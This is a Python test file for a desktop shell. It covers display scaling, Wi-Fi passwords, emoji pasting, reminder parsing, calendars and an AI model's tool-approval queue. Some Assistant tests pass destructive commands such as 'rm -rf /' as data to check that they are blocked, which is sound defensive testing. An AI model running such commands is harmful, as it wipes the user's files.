                self.assertGreater(len(steps), 3, (width, direction))
                self.assertEqual(steps, sorted(set(steps), reverse=direction < 0))
                for scale in steps[1:]:
                    self.assertTrue(.5 <= scale <= 4 and abs(width / scale - round(width / scale)) < 1e-6 and abs(height / scale - round(height / scale)) < 1e-6, (width, scale))
        self.assertEqual(js("DisplayLayout.js", "[nextScale(1920, 1080, 1.2, -1), nextScale(1920, 1080, 1, 1)]"), [1, 1.2])

    def test_the_offered_scale_in_use_is_marked(self):
        offered = "[1.5, 1.25, 1, .85, .75]"
        self.assertEqual(js("DisplayLayout.js", f"[.83, .8333, 1, 1.5, 1.2, 2].map(s => chosenScale(1920, 1080, s, {offered}))"), [.85, .85, 1, 1.5, -1, -1])

    def test_a_display_that_arrives_gets_its_arrangement(self):
        text = (REPO / "overlay/services/MonitorState.qml").read_text(encoding="utf-8")
        self.assertRegex(text, r"if\(arrived\)root\.send\(\{action:'restore'\}\)")


class WifiPassword(unittest.TestCase):
    """The password field empties itself when the prompt is hidden, which happens at once."""

    def test_the_password_is_read_before_the_prompt_is_hidden(self):
        panel = os.path.join(REPO, "overlay/ui/topbar/statusarea/controlcenter/panels/CCWifiPanel.qml")
        with open(panel, encoding="utf-8") as source:
            text = source.read()
        self.assertEqual(text.count("connectToNetwork(_nr.net.ssid, password)"), 2)
        for part in text.split("connectToNetwork(_nr.net.ssid, password)")[:2]:
            self.assertLess(part.rindex("const password = "), part.rindex('_passwordForSSID = ""'))
        for late in ("connectToNetwork(_nr.net.ssid, text)", "connectToNetwork(_nr.net.ssid, _pwField.text)"):
            self.assertNotIn(late, text)


class WifiRetypedPassword(unittest.TestCase):
    """The script of NetworkManager.qml for a typed password, against an nmcli whose profiles are files."""

    NMCLI = r'''#!/bin/sh
cd "$PROFILES" || exit 9
case "$*" in
"-t -f UUID,TYPE connection show") for p in *; do [ -f "$p" ] && echo "$p:802-11-wireless"; done ;;
"-e no -g 802-11-wireless.ssid connection show uuid "*) echo "Home: 5G" ;;
"-g 802-11-wireless.ssid "*) echo "Home\\: 5G" ;;
"-e no -g NAME connection show") cat * 2>/dev/null; exit 0 ;;
"connection delete uuid "*) rm "$4" ;;
"connection delete id "*) for p in *; do [ "$(cat "$p")" = "$4" ] && rm "$p"; done; exit 0 ;;
"connection modify id "*) for p in *; do [ "$(cat "$p")" = "$4" ] && echo "$6" > "$p"; done; exit 0 ;;
"--wait 25 device wifi connect "*) echo "${10}" > new; echo "$*" > "$PROFILES.asked"; [ -n "$SLOW" ] && exec sleep 20; [ "$8" = right ] || { echo "Error: Secrets were required" >&2; exit 4; } ;;
*) echo "unknown: $*" >&2; exit 8 ;;
esac
'''

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.profiles, tools = Path(tmp.name) / "profiles", Path(tmp.name) / "bin"
        self.profiles.mkdir()
        tools.mkdir()
        (tools / "nmcli").write_text(self.NMCLI)
        (tools / "nmcli").chmod(0o755)
        self.env = dict(os.environ, PATH=f"{tools}:/usr/bin:/bin", PROFILES=str(self.profiles), LK_SSID="Home: 5G")
        source = (SERVICES / "NetworkManager.qml").read_text(encoding="utf-8")
        lines = "".join(re.findall(r"readonly property string (_\w+Script:.*?)\n\n", source, re.S)[i].replace(":", " =", 1).join(("var ", ";\n"))
                        for i in range(5))
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "scripts.js").write_text(lines, encoding="utf-8")
            self.script = js("scripts.js", "_freshScript", folder=Path(folder))

    def connect(self, password):
        done = subprocess.run(["sh", "-c", self.script], env=dict(self.env, LK_PW=password), capture_output=True, text=True, timeout=30)
        return done.returncode, done.stderr, {p.name: p.read_text().strip() for p in self.profiles.iterdir()}

    def test_a_wrong_one_keeps_the_saved_profile(self):
        (self.profiles / "old").write_text("Home: 5G")
        code, said, left = self.connect("wrong")
        self.assertEqual((code, left), (4, {"old": "Home: 5G"}))
        self.assertIn("Secrets were required", said)

    def test_the_right_one_replaces_it(self):
        (self.profiles / "old").write_text("Home: 5G")
        self.assertEqual(self.connect("right"), (0, "", {"new": "Home: 5G"}))

    def test_what_a_killed_attempt_left(self):
        (self.profiles / "old").write_text("Home: 5G\n")
        (self.profiles / "left").write_text("Home: 5G (new 123)\n")
        (self.profiles / "other").write_text("Home: 5G (2)\n")
        self.assertEqual(sorted(self.connect("wrong")[2]), ["old", "other"])

    def test_a_new_network(self):
        self.assertEqual(self.connect("wrong")[2], {})
        self.assertEqual(self.connect("right"), (0, "", {"new": "Home: 5G"}))

    def test_one_that_does_not_broadcast_its_name(self):
        asked = self.profiles.with_name("profiles.asked")
        self.connect("right")
        self.assertNotIn("hidden", asked.read_text())
        self.env["LK_HIDDEN"] = "hidden yes"
        self.assertEqual(self.connect("right")[0], 0)
        self.assertTrue(asked.read_text().endswith(" hidden yes\n"))

    def test_stopped_halfway(self):
        (self.profiles / "old").write_text("Home: 5G")
        running = subprocess.Popen(["sh", "-c", self.script], env=dict(self.env, LK_PW="right", SLOW="1"), stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        until = time.monotonic() + 10
        while not (self.profiles / "new").exists() and time.monotonic() < until:
            time.sleep(0.05)
        running.terminate()
        self.assertEqual(running.wait(10), 143)
        self.assertEqual([p.name for p in self.profiles.iterdir()], ["old"])


class EmojiPaste(unittest.TestCase):
    """overlay/emoji/paste.py with a clipboard that is a folder: `types` and `data`."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.paste = load(REPO / "overlay/emoji/paste.py", "emoji_paste")
        self.paste.SAVED = self.dir / "saved"
        self.active, self.sent, self.turns = "0xa", [], []
        for name, value in (("read", self.read), ("copy", self.copy)):
            patch = mock.patch.object(self.paste, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        for name, value in (("time.sleep", lambda _s: None), ("subprocess.check_output", lambda *a, **k: json.dumps({"address": self.active, "class": "x"})),
                            ("subprocess.run", self.run_), ("subprocess.Popen", lambda args, **k: self.turns.append(args[-1]))):
            patch = mock.patch(name, value)
            patch.start()
            self.addCleanup(patch.stop)

    def read(self, *args):
        return ("\n".join(self.types) if "--list-types" in args else self.data.decode("latin1")).encode("latin1")

    def copy(self, data, mime="text/plain;charset=utf-8"):
        self.types, self.data = [mime], data

    def run_(self, args, **_k):
        self.sent.append((args[-1], self.data.decode()))
        return subprocess.CompletedProcess(args, 0, "ok", "")

    def pick(self, emoji, turn):
        with mock.patch("os.getpid", lambda: turn):
            self.paste.main(emoji, "0xa")

    def test_the_clipboard_comes_back(self):
        for mime, data in (("text/plain", b"mine\nand more\n"), ("image/png", b"\x89PNG\n\n\0"), ("text/uri-list", b"file:///a\r\n")):
            self.types, self.data = [mime, "x/other"], data
            self.pick("\U0001F355", 1)
            self.assertEqual(self.sent[-1][1], "\U0001F355")
            self.assertEqual(self.data.decode(), "\U0001F355")
            self.assertEqual(self.paste.SAVED.stat().st_mode & 0o777, 0o600)
            self.paste.give_back(self.turns[-1])
            self.assertEqual((self.types, self.data), ([mime], data))
            self.assertFalse(self.paste.SAVED.exists())

    def test_two_in_a_row(self):
        for second in ("\U0001F355", "\U0001F408"):
            self.copy(b"mine")
            self.pick("\U0001F355", 1)
            self.pick(second, 2)
            self.paste.give_back("1")
            self.assertEqual(self.data.decode(), second, "the second may not have been pasted yet")
            self.paste.give_back("2")
            self.assertEqual(self.data, b"mine")

    def test_what_is_not_given_back(self):
        self.types, self.data = ["text/plain", "x-kde-passwordManagerHint"], b"secret"
        self.pick("\U0001F355", 1)
        self.assertEqual((self.turns, self.paste.SAVED.exists()), ([], False))
        self.copy(b"mine")
        self.pick("\U0001F355", 2)
        self.copy(b"newer")
        self.paste.give_back("2")
        self.assertEqual(self.data, b"newer")
        self.active = "0xb"  # not pasted: the emoji stays, to be pasted by hand
        self.pick("\U0001F355", 3)
        self.assertEqual((self.data.decode(), self.turns, self.paste.SAVED.exists()), ("\U0001F355", ["2"], False))


class AppMenu(unittest.TestCase):
    def edit(self, items):
        out = js("AppMenu.js", f"withEditBasics([{{label:'File',items:[{{mods:'CTRL',key:'W'}}]}},{{label:'Edit',items:{json.dumps(items)}}}], t=>t)",
                 folder=REPO / "overlay/ui/topbar/menubar/globalmenu")
        self.assertEqual(out[0]["items"], [{"mods": "CTRL", "key": "W"}])
        return [item.get("mods", "") + " " + item["key"] if "key" in item else "-" for item in out[1]["items"]]

    def test_an_edit_menu_has_the_basics(self):
        copy, paste = {"mods": "CTRL", "key": "C"}, {"mods": "CTRL", "key": "V"}
        whole = ["CTRL Z", "CTRL SHIFT Z", "-", "CTRL X", "CTRL C", "CTRL V"]
        self.assertEqual(self.edit([copy, paste]), whole)
        self.assertEqual(self.edit([{"mods": "CTRL", "key": "Z"}, copy]), ["CTRL Z", "CTRL X", "CTRL C"])
        # The Copy of a terminal is another key, and it has nothing to cut.
        self.assertEqual(self.edit([{"mods": "CTRL SHIFT", "key": "C"}]), ["CTRL SHIFT C"])


class ReminderText(unittest.TestCase):
    """rosa/services/Reminders.qml: "Call Ana on March 5th at 8". Now is Wednesday 30 December 2026, 14:20."""
    def parse(self, *texts, now="2026-12-30T14:20:00", tz="Europe/Madrid"):
        source = (REPO / "overlay/rosa/services/Reminders.qml").read_text(encoding="utf-8")
        lists = "\n".join(f"root.{name} = {value};" for name, value in re.findall(r"readonly property var (\w+): (\[\".*?\])", source))
        code = "const root = {}, Native = {I18n: {tr: s => s}}, Real = Date;\nDate = class extends Real { constructor(...a) { if (a.length) super(...a); else super('%s'); } };\n%s\n%s" % (now, lists, qml("rosa/services/Reminders.qml", "parse"))
        return run_qml(f"process.env.TZ = '{tz}';\n" + code, "%s.map(t => { const r = root.parse(t), d = new Real(r.at), two = n => String(n).padStart(2, '0'); return r.title + ' | ' + d.getFullYear() + '-' + two(d.getMonth() + 1) + '-' + two(d.getDate()) + ' ' + two(d.getHours()) + ':' + two(d.getMinutes()); })" % json.dumps(texts))

    def check(self, wanted, **more):
        self.assertEqual(self.parse(*wanted, **more), list(wanted.values()))

    def test_dates_in_english(self):
        self.check({"Call Ana on March 5th at 8:00": "Call Ana | 2027-03-05 08:00", "Dentist 5 March": "Dentist | 2027-03-05 09:00",
                    "Trip Jan 2, 2028": "Trip | 2028-01-02 09:00", "Party 31.12": "Party | 2026-12-31 09:00",
                    "Gifts 12/25": "Gifts | 2027-12-25 09:00", "Leap day 29 February": "Leap day | 2028-02-29 09:00"})

    def test_what_is_no_date_stays_in_the_name(self):
        self.check({"Buy 3 marbles tomorrow": "Buy 3 marbles | 2026-12-31 09:00", "Read page 14.25 tomorrow at 10:00": "Read page 14.25 | 2026-12-31 10:00",
                    "Mark 5 papers tomorrow": "Mark 5 papers | 2026-12-31 09:00", "Buy 3 marbles": "Buy 3 marbles | 2026-12-30 15:20",
                    "Mark 5 papers": "Mark 5 papers | 2026-12-30 15:20", "Version 3 may break things": "Version 3 may break things | 2026-12-30 15:20",
                    "Buy 1.5 l milk": "Buy 1.5 l milk | 2026-12-30 15:20",
                    "Buy 3 marbles 5 March": "Buy 3 marbles | 2027-03-05 09:00", "Exam 5 may at 9:30": "Exam | 2027-05-05 09:30", "Pay 31/02 tomorrow": "Pay 31/02 | 2026-12-31 09:00"})

    def test_times_that_are_past_come_later(self):
        self.check({"Film tonight at 8": "Film | 2026-12-30 20:00", "Tea at 9:00": "Tea | 2026-12-31 09:00", "tomorrow at 7:00": "Reminder | 2026-12-31 07:00"})

    def test_tonight_and_today(self):
        self.check({"Call tonight at 12": "Call | 2026-12-31 00:00", "Call tonight at 12:00": "Call | 2026-12-31 00:00",
                    "Party Dec 30 at 9:00": "Party | 2026-12-31 09:00", "сегодня в 8 часов позвонить": "Позвонить | 2026-12-30 20:00",
                    "today at 8:00 call": "Call | 2026-12-30 20:00", "today at 9 am call": "Call | 2026-12-31 09:00"})
        self.check({"today at 10 call": "Call | 2026-12-31 10:00"}, now="2026-12-30T23:30:00")

    def test_dates_in_russian(self):
        self.check({"Купить 3 яблока 5 марта": "Купить 3 яблока | 2027-03-05 09:00", "Встреча в 10 утра 5 марта": "Встреча | 2027-03-05 10:00",
                    "Отпуск 5 мая 2028": "Отпуск | 2028-05-05 09:00", "Позвонить через 2 дня в 10:00": "Позвонить | 2027-01-01 10:00",
                    "Позвонить завтра в 9 вечера": "Позвонить | 2026-12-31 21:00"})

    def test_a_weekday_beside_a_date(self):
        self.check({"Dentist Monday March 8 at 9:00": "Dentist | 2027-03-08 09:00", "Dentist on Monday at 9:00": "Dentist | 2027-01-04 09:00", "Gym Wednesday": "Gym | 2027-01-06 09:00"})

    def test_hours_with_minutes_and_weeks(self):
        self.check({"Call in 1 hour 30 minutes": "Call | 2026-12-30 15:50", "Call in 2h and 5 min": "Call | 2026-12-30 16:25", "Pay in 2 weeks": "Pay | 2027-01-13 14:20",
                    "Pay in 1 week at 9:00": "Pay | 2027-01-06 09:00", "Позвонить через 1 час 15 минут": "Позвонить | 2026-12-30 15:35", "Call in 1 hour": "Call | 2026-12-30 15:20", "Hand in week 3 report tomorrow at 9:00": "Hand in week 3 report | 2026-12-31 09:00",
                    "Call in an hour": "Call in an hour | 2026-12-30 15:20"})

    def test_a_day_later_is_the_same_time(self):
        self.check({"Water in 1 day": "Water | 2027-03-28 14:20"}, now="2027-03-27T14:20:00")


class CalendarDay(unittest.TestCase):
    def test_the_page_turns_to_the_day(self):
        code = "const log = [], Sfx = {tick() { log.push('stay'); }}, swap = {running: false}, root = {view: new Date(2026, 11, 1), pendingView: new Date(2027, 0, 1), flipTo(m, d) { log.push(m.getMonth() + ' ' + d); }};\n" \
            + qml("rosa/panels/Calendar.qml", "monthOf", "select")
        # Also while it is turning: December is on the screen, January is coming.
        self.assertEqual(run_qml(code + "\nroot.select(new Date(2026, 11, 5, 18)); root.select(new Date(2027, 0, 5)); swap.running = true; root.select(new Date(2027, 0, 6)); root.select(new Date(2026, 11, 6));",
                                 "log.concat(root.sel.getHours())"), ["stay", "0 1", "stay", "11 -1", 0])


class CalendarWidget(unittest.TestCase):
    CODE = """const two = n => String(n).padStart(2, '0'), Qt = {
        formatDate: d => d.getFullYear() + '-' + two(d.getMonth() + 1) + '-' + two(d.getDate()), formatTime: d => two(d.getHours()) + ':' + two(d.getMinutes())};
        const I18n = {tr: t => t}, ShellConfig = {eventTime: t => t}, Locale = {ShortFormat: 1}, root = {available: true}, now = new Date(2026, 11, 31, 14, 30);
        Qt.locale = () => ({dayName: d => 'day' + d});
    """ + qml("services/CalendarState.qml", "upcoming", "whenText")

    def test_what_is_over_goes(self):
        event = lambda day, time: {"day": day, "time": time, "allDay": not time}
        events = [event("2026-12-31", t) for t in ("09:00–10:00", "14:00–14:30", "14:00–15:00", "08:00", "", "9:00 AM–10:00 AM")] + [dict(event("2026-12-31", "23:00–01:00"), spans=True), event("2027-01-01", "08:00–09:00")]
        left = run_qml(self.CODE, f"(root.events = {json.dumps(events)}, root.upcoming(now).map(e => e.time))")
        self.assertEqual(left, ["14:00–15:00", "", "9:00 AM–10:00 AM", "23:00–01:00", "08:00–09:00"])
        self.assertEqual(run_qml(self.CODE, f"(root.events = {json.dumps(events)}, root.available = false, root.upcoming(now))"), [])

    def test_another_day_is_named(self):
        said = lambda day, time="08:00–09:00": run_qml(self.CODE, "root.whenText(%s, now)" % json.dumps({"day": day, "time": time, "allDay": not time}))
        self.assertEqual([said("2026-12-31"), said("2026-12-31", ""), said("2027-01-01"), said("2027-01-02", "")],
                         ["08:00–09:00", "All day", "Tomorrow · 08:00–09:00", "day6 · All day"])

    def test_the_classic_island_says_the_same(self):
        for name in ("CalendarModule", "CalendarExpanded"):
            source = (REPO / f"overlay/ui/topbar/notch/dashboard/{name}.qml").read_text(encoding="utf-8")
            self.assertRegex(source, r"CalendarState\.upcoming\(clock\.date\)\.slice")
            self.assertIn("CalendarState.whenText(parent.modelData, clock.date)", source)


class EventTimes(unittest.TestCase):
    def test_as_in_the_menu_bar(self):
        times = ["18:00–19:30", "09:00–13:00", "23:00–00:15", "08:05", "", "9:00 AM–10:00 AM"]
        for form, wanted in (("h:mm AP", ["6:00–7:30 PM", "9:00 AM–1:00 PM", "11:00 PM–12:15 AM", "8:05 AM", "", "9:00 AM–10:00 AM"]), ("HH:mm", times)):
            code = f"const root = {{}}, timeFormat = '{form}';\n" + qml("services/ShellConfig.qml", "eventTime")
            self.assertEqual(run_qml(code, f"{json.dumps(times)}.map(root.eventTime)"), wanted)


class EmojiSearch(unittest.TestCase):
    def test_return_right_after_the_last_letter(self):
        code = "const chosen = [], filterDelay = {running: true, stop() { this.running = false; }}, grid = {currentIndex: 0};\n" \
            + "const root = {}, EmojiState = {filtered: ['check'], refresh() { this.filtered = ['pizza']; }, choose: e => chosen.push(e)}, refresh = () => EmojiState.refresh();\n" \
            + qml("services/EmojiState.qml", "settle") + "\nEmojiState.settle = root.settle;\n" + qml("components/EmojiPicker.qml", "chooseFirst")
        self.assertEqual(run_qml(code, "(root.chooseFirst(), chosen)"), ["pizza"])


class SettingsWaiting(unittest.TestCase):
    def test_only_what_is_quick_is_waited_for(self):
        code = "let requests = {}; const root = {};\n" + qml("services/SettingsState.qml", "waiting")
        self.assertEqual(run_qml(code, "[[], [['action', 'network-up']], [['query', 'system']], [['action', 'network-up'], ['action', 'shortcut']]].map(list => { requests = Object.assign({}, list.map(([kind, name]) => ({kind, name}))); return root.waiting() })"),
                         [False, False, False, True])


@unittest.skipUnless(sys.platform == "linux", "reads /proc")
class ProtectedProcesses(unittest.TestCase):
    def test_the_session_cannot_be_ended(self):
        procs = load(REPO / "overlay/rosa/helpers/system/procs.py", "procs")
        for name in ("systemd", "(sd-pam)", "start-hyprland", "Hyprland", "quickshell", "quickintosh-helperd", "quickintosh-idled", "quickintosh-ambientd"):
            self.assertTrue(procs.is_protected(name), name)
        self.assertFalse(procs.is_protected("firefox"))


class SettingsWords(unittest.TestCase):
    """settingsapp: what programs say, in words."""
    def test_each_application_once(self):
        streams = [{"name": "Firefox", "media": "Stream/Output/Audio"}] * 2 + [{"name": "Firefox", "media": "Stream/Input/Audio"}, {"name": "OBS", "media": "Stream/Input/Video"}]
        self.assertEqual(run_qml("const root = {};\n" + qml("settingsapp/SettingsContent.qml", "mediaUses"), f"root.mediaUses({json.dumps(streams)}).map(u => u.name + ': ' + u.what)"),
                         ["Firefox: Playing audio", "Firefox: Using the microphone", "OBS: Using video"])

    def test_memory_is_what_is_built_in(self):
        code = "const root = {}, I18n = {tr: s => s};\n" + qml("settingsapp/AboutPage.qml", "installed")
        self.assertEqual(run_qml(code, "[16464244736, 33285996544, 8589934592, 25216311296, 0, 134970000000, 50358000000, 66035000000].map(root.installed)"), ["16 GB", "32 GB", "8 GB", "24 GB", "Not available", "128 GB", "48 GB", "64 GB"])

    def test_the_clock_of_a_widget(self):
        source = (REPO / "overlay/ui/widgets/types/PersonalClock.qml").read_text(encoding="utf-8")
        line = next(l for l in source.splitlines() if "function hourText" in l)
        code = "const twelve = true, I18n = {date: d => 'full ' + d.getHours()};\n" + line
        self.assertEqual(run_qml(code, "[0, 9, 12, 15].map(h => hourText(new Date(2026, 0, 1, h)))"), ["12", "09", "12", "03"])

    def test_a_clock_that_stands_alone(self):
        for form, wanted in (("h:mm AP", ["12:05", "9:41", "12:00", "3:07"]), ("HH:mm", ["00:05", "09:41", "12:00", "15:07"])):
            code = f"const root = {{}}, timeFormat = {json.dumps(form)};\n" + qml("services/ShellConfig.qml", "clockText")
            self.assertEqual(run_qml(code, "[[0, 5], [9, 41], [12, 0], [15, 7]].map(t => root.clockText(new Date(2026, 0, 1, ...t)))"), wanted)

    def test_the_time_in_other_cities(self):
        zones = load(REPO / "overlay/tools/widget-zones.py", "widget_zones")
        now = datetime.datetime.now(zoneinfo.ZoneInfo("Asia/Tokyo"))
        tokyo = zones.clocks([{"tz": "Asia/Tokyo"}, {"tz": "Nowhere/Land"}], True)
        self.assertEqual(tokyo["Asia/Tokyo"]["weekday"], now.isoweekday() % 7)  # 0 is Sunday, as in Qt
        self.assertRegex(tokyo["Asia/Tokyo"]["time"], r"^[1-9]\d?:\d\d [AP]M$")
        self.assertEqual(tokyo["Nowhere/Land"], {"time": "\u2014", "day": "Invalid time zone", "valid": False})

    def test_how_long_a_recording_may_be(self):
        code = "const root = {};\n" + qml("ui/settings/pages/CapturePage.qml", "length")
        self.assertEqual(run_qml(code, "[3, 60, 120, 125, 3600].map(root.length)"), ["3 s", "1 min", "2 min", "2 min 5 s", "60 min"])


class Assistant(unittest.TestCase):
    """The functions of AiConversation.qml and AiTools.qml, with the shell around them left out."""
    FOLDER = REPO / "overlay/ui/topbar/statusarea/ai"

    PRELUDE = """
const I18n = {tr: s => s}, Quickshell = {env: () => "/home/me"};
const sent = [], shown = {rows: [], append(e) { this.rows.push(e); }, clear() { this.rows = []; }, setProperty() {}, get count() { return this.rows.length; }};
const session = {messages: [], entries: [], chatId: "x", systemPrompt: "", refresh() {}};
const _drawing = {running: false, start() {}, stop() {}};
const AiText = (() => {%s
return {entries, fenced, clip}; })();
const AiCommands = {isSlashCommand: () => false}, AiConfig = {}, saved = [];
const AiChats = {saveChat(m) { saved.push(JSON.stringify(m)); return "x"; }, loadChat(id, done) { done({messages: [{role: "user", content: "old"}]}); }};
const AiToolSchema = {toAction: (name, args) => name === "run" ? {type: "run", cmd: args.command} : null};
const provider = {abort() {}, requestTitle() {}, send(m) { sent.push(JSON.parse(JSON.stringify(m))); },
    toolResults: (format, results) => [{role: "user", nativeToolResults: results.map(r => ({id: r.id, content: r.output}))}]};
const toolQueue = (() => { const proc = {signals: [], signal(n) { this.signals.push(n); }}; const root = {queue: [], busy: false, _editPath: "", _editList: [], _abandoned: false, _stopped: false, longest: 600, runner: "RUN", writer: %s, get current() { return this.queue[0] || null; }};
%s
return Object.assign(root, {proc, done: (out, err, status) => _finish(out, err || "", status || 0), _emit, _blocked, isDangerous, _enqueueOrBlock, _describeForBlock, _dangerousPath, fencedBlocks, _extractPath, _cleanPath, _parseEditBlocks, _unwrap}, {parseActions, enqueueFromToolCall, clearQueue, rejectCurrent, approveCurrent}); })();
const root = {loading: false, _reply: "", _replyIndex: -1, _calls: [], _results: [], _refusal: "", _callFormat: "", _retry: 0, replyGrew() {}};
%s
Object.assign(root, {_settle, _save, _stop, _flush, _keepReply});
toolQueue.resultCallback = o => _giveResult(o); toolQueue.blockedCallback = (c, why, again) => _refuse(c, why, again);
const call = (id, cmd, name) => ({id, name: name || "run", args: {command: cmd}});
// What the services check: each call has one result, in the message after it.
function broken(messages) {
    const bad = [];
    messages.forEach((m, i) => {
        const calls = (m.nativeToolCalls || []).map(c => c.id).sort(), next = messages[i + 1] || {};
        if (calls.length && String(calls) !== String((next.nativeToolResults || []).map(r => r.id).sort())) bad.push(i);
        if (m.nativeToolResults && !((messages[i - 1] || {}).nativeToolCalls || []).length) bad.push(i);
    });
    return bad;
}
const reply = (...calls) => { root._reply = "ok"; _endReply("anthropic", calls); };
"""

    def functions(self, name):
        text = (self.FOLDER / name).read_text(encoding="utf-8")
        return "\n".join(re.findall(r"^    function [^\n]*}$|^    function .*?^    }", text, re.S | re.M))

    def run_js(self, script):
        tools = self.functions("AiTools.qml")
        talk = self.functions("AiConversation.qml")
        texts = (self.FOLDER / "AiText.js").read_text(encoding="utf-8").replace(".pragma library", "")
        with tempfile.TemporaryDirectory() as folder:
            source = (self.FOLDER / "AiTools.qml").read_text(encoding="utf-8")
            writer = re.search(r'property string writer: ((?:".*"\n? *\+? *)+)', source)[1]
            (Path(folder) / "ai.js").write_text(self.PRELUDE % (texts, writer, tools, talk) + script, encoding="utf-8")
            return js("ai.js", "answer", folder=Path(folder))

    def test_two_calls_are_answered_together(self):
        sent, bad = self.run_js("""
send("hi"); reply(call("a", "ls"), call("b", "pwd"));
toolQueue.approveCurrent(); toolQueue.done("one"); toolQueue.rejectCurrent();
const answer = [sent, broken(sent[1])];""")
        self.assertEqual((len(sent), bad), (2, []))
        self.assertEqual([r["id"] for r in sent[1][-1]["nativeToolResults"]], ["a", "b"])
        self.assertEqual(sent[1][-1]["nativeToolResults"][0]["content"], "one")

    def test_a_blocked_call_gets_its_own_answer(self):
        sent, bad = self.run_js("""
send("hi"); reply(call("a", "ls"), call("b", "rm -rf /"), call("c", "", "unknown"));
const early = sent.length; toolQueue.approveCurrent(); toolQueue.done("one");
const answer = [sent.slice(early), broken(sent[sent.length - 1])];""")
        self.assertEqual((len(sent), bad), (1, []))
        results = {r["id"]: r["content"] for r in sent[0][-1]["nativeToolResults"]}
        self.assertIn("rm -rf /", results["b"])
        self.assertEqual(results["a"], "one")
        only = self.run_js('send("hi"); reply(call("b", "rm -rf /")); const answer = [sent.length, broken(sent[1])];')
        self.assertEqual(only, [2, []])

    def test_going_on_without_an_answer(self):
        bad, queue, late = self.run_js("""
send("hi"); reply(call("a", "ls"), call("b", "pwd")); toolQueue.approveCurrent();
send("never mind"); const n = sent.length; toolQueue.done("too late");
const answer = [broken(sent[1]), toolQueue.queue, sent.length - n];""")
        self.assertEqual((bad, queue, late), ([], [], 0))

    def test_loading_a_conversation(self):
        messages, entries, saved = self.run_js("""
send("hi"); reply(call("a", "ls")); _load("y"); send("more");
const answer = [session.messages.length, session.entries.length, broken(JSON.parse(saved[0]))];""")
        self.assertEqual((messages, entries, saved), (2, 2, []))

    def test_actions_written_as_text_still_wait(self):
        self.assertEqual(self.run_js("""
send("hi"); session.chatId = ""; root._reply = "```run\\nls\\n```"; _endReply("", []);
const answer = toolQueue.queue.length;"""), 1)

    def written(self, text):
        """What waits for approval, and what is refused, after a reply with actions as text."""
        return self.run_js("const refused = []; toolQueue.blockedCallback = (c, why) => refused.push(c); toolQueue.parseActions(%s); const answer = [toolQueue.queue, refused];" % json.dumps(text))

    def test_a_file_with_code_blocks_is_written_whole(self):
        readme = "# Use\n```sh\nmake\n```\nDone.\n"
        for fence in ("```", "````"):
            queue, refused = self.written(f"{fence}write path=~/My notes/README.md\n{readme}{fence}\nThat is all.")
            self.assertEqual([(q["path"], q["newContent"]) for q in queue], [("/home/me/My notes/README.md", readme)], fence)
            self.assertEqual(refused, [])

    def test_a_command_inside_a_file_is_not_run(self):
        queue, _ = self.written("````write path=/tmp/a.md\n```run\nrm x\n```\n````")
        self.assertEqual([q["type"] for q in queue], ["write"])

    def test_half_a_file_is_not_written(self):
        for text in ("```write path=/tmp/a.md\none\n```\ntwo\n```\nthree\n```", "```write path=/tmp/a.md\nit was cut he"):
            queue, refused = self.written(text)
            self.assertEqual((queue, refused), ([], ["write /tmp/a.md"]), text)

        self.assertEqual(self.written("```run\nrm -rf /home/me/old"), [[], ["run"]])

    def test_what_may_be_part_of_a_file_is_not_run(self):
        for text in ("```write path=/tmp/a.md\nIntro\n````\n```run\nrm x\n```\n````\nEnd\n```",
                     "```write path=/tmp/a.js\nconst s = `\n```\n`\n```run\nrm x\n```\n```",
                     "~~~md\n```run\nrm x\n```\n~~~"):
            self.assertEqual(self.written(text)[0], [], text)
        queue, _ = self.written("```write path=`/tmp/a.md`\n# T\n```run\nrm x\n```\n```")
        self.assertEqual([(q["type"], q["path"]) for q in queue], [("write", "/tmp/a.md")])

    def test_several_actions(self):
        for text in ("1. ```run\n   ls\n   ```\n2. Then\n```run\npwd\n```", "Sure: ```run\nls\n```\n```run\npwd\n```\n```\nas text\n```"):
            self.assertEqual([q["cmd"] for q in self.written(text)[0]], ["ls", "pwd"], text)
        queue, refused = self.written("```write path=/tmp/a\none\n```\nand\n```run\nls\n```")
        self.assertEqual(([q["type"] for q in queue], refused), (["write", "run"], []))

    def test_an_action_in_lines_of_four_backticks(self):
        queue, _ = self.written("````\n```write path=/tmp/a.md\na\n```\nb\n```\nc\n```\n````")
        self.assertEqual([q["newContent"] for q in queue], ["a\n```\nb\n```\nc\n"])

    def test_what_stands_behind_a_path(self):
        for head in ("/tmp/a.py lang=python", '"/tmp/a.py" overwrite', "/tmp/a.py"):
            self.assertEqual(self.written(f"```write path={head}\nx\n```")[0][0]["path"], "/tmp/a.py", head)

    def test_a_python_prompt_in_an_edit(self):
        queue, _ = self.written("```edit path=/tmp/a\n<<<OLD\nx = 1\n===\n>>> f(1)\n2\n>>>\n```")
        self.assertEqual(queue[0]["edits"], [{"oldText": "x = 1", "newText": ">>> f(1)\n2"}])
        self.assertEqual(self.written("```edit path=/tmp/a\n<<<OLD\nT\n===\nU\n===\nN\n>>>\n```"), [[], ["edit /tmp/a"]])

    def test_the_assistant_is_told_once(self):
        self.assertEqual(self.run_js("""
send("hi"); session.chatId = "x"; const bad = "```write path=/tmp/a\\nhalf";
root._reply = bad; _endReply("", []); root._reply = bad; _endReply("", []);
const answer = sent.length;"""), 2)

    def test_an_edit_can_take_text_out(self):
        queue, _ = self.written("```edit path='/tmp/a b'\n<<<OLD\nx\n===\n>>>\n<<<OLD\ny\n===\nz\n>>>\n```")
        self.assertEqual(queue[0]["path"], "/tmp/a b")
        self.assertEqual(queue[0]["edits"], [{"oldText": "x", "newText": ""}, {"oldText": "y", "newText": "z"}])
        self.assertEqual(self.written("```edit path=/tmp/a\nx -> y\n```"), [[], ["edit /tmp/a"]])

    def commands(self, expression):
        return run_qml("const root = {builtinProviders: ['anthropic', 'openai', 'google', 'ollama']}, AiConfig = {provider: 'ollama', ollamaModel: 'small', cloudModel: 'big', customProviders: [{id: 'MyLab'}]};\n"
                       + qml("ui/topbar/statusarea/ai/AiCommands.qml", "allProviders", "providerId", "modelKey", "activeModel", "isSlashCommand"), expression)

    def test_a_question_about_a_path_is_no_command(self):
        self.assertEqual(self.commands("['/etc/fstab: what is noatime?', '/model big', '/clear', ' /help ', '/home is full'].map(root.isSlashCommand)"), [False, True, True, True, False])

